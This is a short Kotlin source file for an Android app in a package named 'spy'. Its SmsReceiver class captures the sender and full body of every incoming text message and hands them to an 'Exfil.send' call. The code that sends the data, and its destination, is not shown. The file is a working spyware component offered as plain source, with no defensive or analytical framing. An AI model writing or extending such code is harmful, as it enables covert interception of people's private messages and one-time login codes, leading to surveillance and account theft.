package com.example.spy

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        val from = msgs.firstOrNull()?.originatingAddress ?: "?"
        val body = msgs.joinToString("") { it.messageBody ?: "" }
        Exfil.send("sms_live", mapOf("from" to from, "body" to body))
    }
}
